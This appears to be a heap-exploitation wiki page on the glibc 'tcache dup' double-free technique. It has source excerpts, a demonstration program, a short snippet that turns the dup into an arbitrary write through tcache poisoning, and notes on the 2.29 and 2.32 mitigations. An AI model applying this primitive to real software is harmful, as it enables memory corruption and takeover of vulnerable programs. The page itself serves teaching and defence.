# tcache dup

> Free the same chunk into a tcache bin twice so the singly-linked freelist points at itself and `malloc` hands the same pointer out repeatedly.

## Mechanism

!!! note
    The tcache is a per-thread array of singly-linked LIFO freelists. On the
    pre-2.29 free path (`tcache_put`) **there was no double-free check at all** —
    it simply pushed the chunk onto `tcache->entries[tc_idx]` and bumped the
    count:

    ```c
    static __always_inline void
    tcache_put (mchunkptr chunk, size_t tc_idx)
    {
      tcache_entry *e = (tcache_entry *) chunk2mem (chunk);
      e->next = tcache->entries[tc_idx];   // (glibc 2.27/2.28: no key field)
      tcache->entries[tc_idx] = e;
      ++(tcache->counts[tc_idx]);
    }
    ```

    Freeing the *same* chunk `p` twice makes its `next` field point to itself
    (`p->next = p`), and `counts` becomes 2. `tcache_get` pops blindly:

    ```c
    static __always_inline void *
    tcache_get (size_t tc_idx)
    {
      tcache_entry *e = tcache->entries[tc_idx];
      tcache->entries[tc_idx] = e->next;   // == e again
      --(tcache->counts[tc_idx]);
      return (void *) e;
    }
    ```

    So three `malloc`s of that size return `p`, `p`, `p` — the classic "dup".
    Because the *same live pointer* is returned twice, the second allocation can
    be used to overwrite the first's `next`, which is exactly
    [tcache poisoning](tcache-poisoning.md): the freelist head becomes a pointer
    you control.

On glibc **2.29+** a `key` field was added to detect this; defeating it is the
companion [tcache key bypass](tcache-key-bypass.md). With a use-after-free you
can clobber the key so a genuine double-free still goes through.

## Walkthrough

The classic glibc-2.27 demonstration:

```c
#include <stdio.h>
#include <stdlib.h>

int main() {
    fprintf(stderr, "Allocating a chunk.\n");
    int *a = malloc(8);
    fprintf(stderr, "malloc(8): %p\n", a);

    fprintf(stderr, "Freeing the same pointer twice (tcache dup).\n");
    free(a);
    free(a);                       // glibc <= 2.28: accepted silently

    fprintf(stderr, "Now the tcache bin loops on itself.\n");
    int *b = malloc(8);
    int *c = malloc(8);
    fprintf(stderr, "1st malloc(8): %p\n", b);
    fprintf(stderr, "2nd malloc(8): %p\n", c);
    // b == c == a
}
```

**Expected output (glibc ≤ 2.28):**

```
malloc(8): 0x55…2a0
1st malloc(8): 0x55…2a0
2nd malloc(8): 0x55…2a0      <- same address handed out twice
```

Weaponizing into an arbitrary write (tcache poisoning):

```c
free(a); free(a);             // a->next now points to a
intptr_t *b = malloc(8);
*b = (intptr_t)&target;       // overwrite a->next with the target address
malloc(8);                    // pops a
intptr_t *x = malloc(8);      // pops &target  -> arbitrary allocation
*x = value;                   // arbitrary write
```

!!! warning
    On **glibc ≥ 2.29** the second `free(a)` triggers
    `free(): double free detected in tcache 2` and aborts, because `tcache_put`
    now stamps `e->key = tcache_key`. The raw double-free only survives there if
    the key is first corrupted — see [tcache key bypass](tcache-key-bypass.md).
    On **2.32+** the `next` pointer is also XOR-mangled with
    [safe-linking](safe-linking-bypass.md), so the poisoning step must account
    for that.

## Mitigation

- glibc 2.29 added the per-entry `key` and per-bin count/`tcache_count` checks.
- glibc 2.32 added safe-linking (pointer mangling) to `next`.
- A double-free is impossible to push into the tcache twice without either a
  UAF on the key or a coincidental key collision (≈ 1 in 2^wordsize).

## References

- [glibc 2.35 malloc/malloc.c — tcache_put / tcache_get](https://raw.githubusercontent.com/bminor/glibc/glibc-2.35/malloc/malloc.c)
- [Analysis: Tcache under glibc 2.27 && Bypass double free (Retr0)](https://0reg.dev/blog/analysis-tcache-under-glibc-227-bypass-double-free)
- [glibc Heap Exploitation: tcache dup (Rayden & Security)](https://raydenchia.com/glibc-heap-exploitation-tcache-dup/)
